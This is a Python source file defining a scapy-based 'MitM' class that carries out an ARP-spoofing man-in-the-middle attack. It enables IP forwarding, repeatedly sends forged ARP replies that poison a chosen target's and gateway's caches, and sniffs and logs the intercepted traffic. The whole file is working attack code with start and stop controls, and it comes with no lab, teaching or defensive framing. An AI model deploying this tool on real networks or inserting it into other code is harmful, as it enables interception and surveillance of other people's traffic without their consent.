from scapy.all import ARP, Ether, sendp, sniff, wrpcap
import threading
import time

class MitM:
    def __init__(self, interface="eth0"):
        self.interface = interface
        self.running = False
        self.thread = None
        self.packet_log = []

    def enable_ip_forwarding(self):
        try:
            with open("/proc/sys/net/ipv4/ip_forward", "w") as f:
                f.write("1")
            return True
        except Exception:
            return False

    def disable_ip_forwarding(self):
        try:
            with open("/proc/sys/net/ipv4/ip_forward", "w") as f:
                f.write("0")
        except Exception:
            pass

    def arp_spoof(self, target_ip, gateway_ip, target_mac, gateway_mac):
        """
        Sends ARP responses to target telling it we are the gateway,
        and to gateway telling it we are the target.
        """
        packet_target = ARP(op=2, pdst=target_ip, hwdst=target_mac, psrc=gateway_ip)
        packet_gateway = ARP(op=2, pdst=gateway_ip, hwdst=gateway_mac, psrc=target_ip)

        while self.running:
            try:
                sendp(Ether(dst=target_mac)/packet_target, verbose=False, iface=self.interface)
                sendp(Ether(dst=gateway_mac)/packet_gateway, verbose=False, iface=self.interface)
                time.sleep(2)
            except Exception as e:
                print(f"ARP Spoof error: {e}")
                break

    def start_attack(self, target_ip, gateway_ip, target_mac, gateway_mac):
        self.running = True
        self.enable_ip_forwarding()

        # Start ARP Spoofing Thread
        self.thread = threading.Thread(target=self.arp_spoof, args=(target_ip, gateway_ip, target_mac, gateway_mac))
        self.thread.daemon = True
        self.thread.start()

        # Start Sniffing (Simplified)
        self.sniff_thread = threading.Thread(target=self.sniff_packets)
        self.sniff_thread.daemon = True
        self.sniff_thread.start()

    def sniff_packets(self):
        # Filter for interesting traffic (HTTP, DNS, etc.)
        def packet_callback(packet):
            if packet.haslayer(ARP):
                return
            summary = packet.summary()
            self.packet_log.append(summary)
            if len(self.packet_log) > 100:
                self.packet_log.pop(0)

        sniff(iface=self.interface, prn=packet_callback, store=0, stop_filter=lambda x: not self.running)

    def stop_attack(self):
        self.running = False
        self.disable_ip_forwarding()
        if self.thread:
            self.thread.join(timeout=1)
        if hasattr(self, 'sniff_thread'):
            self.sniff_thread.join(timeout=1)

    def get_logs(self):
        return self.packet_log
